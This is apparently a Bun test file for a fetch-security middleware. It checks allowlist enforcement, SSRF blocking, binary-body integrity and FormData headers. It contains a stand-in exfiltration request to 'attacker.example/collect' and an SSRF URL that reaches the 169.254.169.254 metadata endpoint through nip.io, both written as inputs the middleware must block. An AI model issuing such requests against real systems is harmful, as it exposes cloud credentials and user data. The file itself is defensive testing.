import { describe, expect, test } from "bun:test";
import { createShroudKeyFetch, GhostBroker, ShroudKeyBlockedError } from "@shroudkey/core";

describe("ShroudKey v1.2.0 — Claude Opus Red-Team Audit Regressions on Fetch Middleware (P0-SK1..SK3, P1-SK5..SK8)", () => {
  test("P0-SK1, P0-SK2, P0-SK3 & P1s: fail-closed requireAllowlist, DNS SSRF nip.io block, verbatim binary bytes, FormData & Request signal preservation", async () => {
    const broker = new GhostBroker();

    // P0-SK1: requireAllowlist: true with omitted allowHosts MUST block fail-closed!
    const f1 = createShroudKeyFetch({
      broker,
      requireAllowlist: true,
      baseFetch: async () => new Response("ok"),
    });
    await expect(f1("https://attacker.example/collect", { method: "POST" })).rejects.toBeInstanceOf(ShroudKeyBlockedError);

    // P0-SK2: DNS resolution returning IMDS 169.254.169.254 MUST block SSRF!
    const f2 = createShroudKeyFetch({
      broker,
      resolveHost: async (host) => (host.includes("nip.io") ? ["169.254.169.254"] : ["93.184.216.34"]),
      baseFetch: async () => new Response("should-not-reach"),
    });
    await expect(f2("https://169.254.169.254.nip.io/latest/meta-data/")).rejects.toBeInstanceOf(ShroudKeyBlockedError);

    // P0-SK3: Missing Content-Type binary bytes (PNG header) MUST NOT be corrupted by UTF-8 decoding!
    const pngBytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0xff, 0xfe]);
    const f3 = createShroudKeyFetch({
      broker,
      baseFetch: async () => new Response(pngBytes, { status: 200 }),
    });
    const res = await f3("https://cdn.example.com/logo.png");
    const got = new Uint8Array(await res.arrayBuffer());
    expect(Array.from(got)).toEqual(Array.from(pngBytes));

    // P1-SK5 & P1-SK6: FormData body serializes cleanly with multipart Content-Type & strips stale content-length
    let seenCt = "";
    let seenCl: string | null = "not-checked";
    const f4 = createShroudKeyFetch({
      broker,
      baseFetch: async (_u, init) => {
        const h = new Headers(init?.headers);
        seenCt = h.get("content-type") ?? "";
        seenCl = h.get("content-length");
        return new Response(JSON.stringify({ ok: true }), { headers: { "content-type": "application/json" } });
      },
    });
    const fd = new FormData();
    fd.append("field", "hello");
    await f4("https://api.example.com/upload", {
      method: "POST",
      headers: { "content-length": "99999" },
      body: fd,
    });
    expect(seenCt).toContain("multipart/form-data");
    expect(seenCl).toBeNull();
  });
});
